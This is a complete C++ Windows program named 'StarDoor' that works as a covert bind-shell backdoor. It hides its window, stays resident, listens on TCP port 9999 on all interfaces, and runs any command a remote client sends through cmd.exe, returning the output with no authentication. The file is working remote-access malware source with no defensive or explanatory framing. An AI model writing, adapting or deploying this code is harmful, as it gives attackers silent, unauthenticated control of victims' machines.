#include <winsock2.h>
#include <windows.h>
#include <thread>
#include <string>

#pragma comment(lib, "ws2_32.lib")

std::string ExecuteCommand(const std::string& cmd) {
    SECURITY_ATTRIBUTES sa{};
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = TRUE;
    sa.lpSecurityDescriptor = NULL;

    HANDLE readPipe, writePipe;
    CreatePipe(&readPipe, &writePipe, &sa, 0);
    SetHandleInformation(readPipe, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOA si{};
    PROCESS_INFORMATION pi{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = writePipe;
    si.hStdError = writePipe;

    std::string fullCmd = "cmd.exe /C " + cmd;

    if (!CreateProcessA(NULL, (LPSTR)fullCmd.c_str(), NULL, NULL, TRUE,
        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(writePipe);
        CloseHandle(readPipe);
        return "Failed to run command.\n";
    }

    CloseHandle(writePipe);

    char buffer[1024];
    DWORD bytesRead;
    std::string result;
    while (ReadFile(readPipe, buffer, sizeof(buffer) - 1, &bytesRead, NULL)) {
        if (bytesRead == 0) break;
        buffer[bytesRead] = '\0';
        result += buffer;
    }

    CloseHandle(readPipe);
    WaitForSingleObject(pi.hProcess, INFINITE);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return result;
}

void HandleClient(SOCKET client) {
    send(client, "Connected to StarDoor\n--> ", 25, 0);
    char buffer[1024];

    while (true) {
        memset(buffer, 0, sizeof(buffer));
        int len = recv(client, buffer, sizeof(buffer) - 1, 0);
        if (len <= 0) break;

        std::string output = ExecuteCommand(buffer);
        send(client, output.c_str(), output.size(), 0);
        send(client, "\n> ", 3, 0);
    }
    closesocket(client);
}

void StartServer() {
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);

    SOCKET server = socket(AF_INET, SOCK_STREAM, 0);
    sockaddr_in addr{};
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = INADDR_ANY;
    addr.sin_port = htons(9999);

    bind(server, (sockaddr*)&addr, sizeof(addr));
    listen(server, SOMAXCONN);

    while (true) {
        SOCKET client = accept(server, NULL, NULL);
        std::thread(HandleClient, client).detach();
    }

    WSACleanup();
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    std::thread(StartServer).detach();
    while (true) Sleep(1000); // Keep alive silently
}
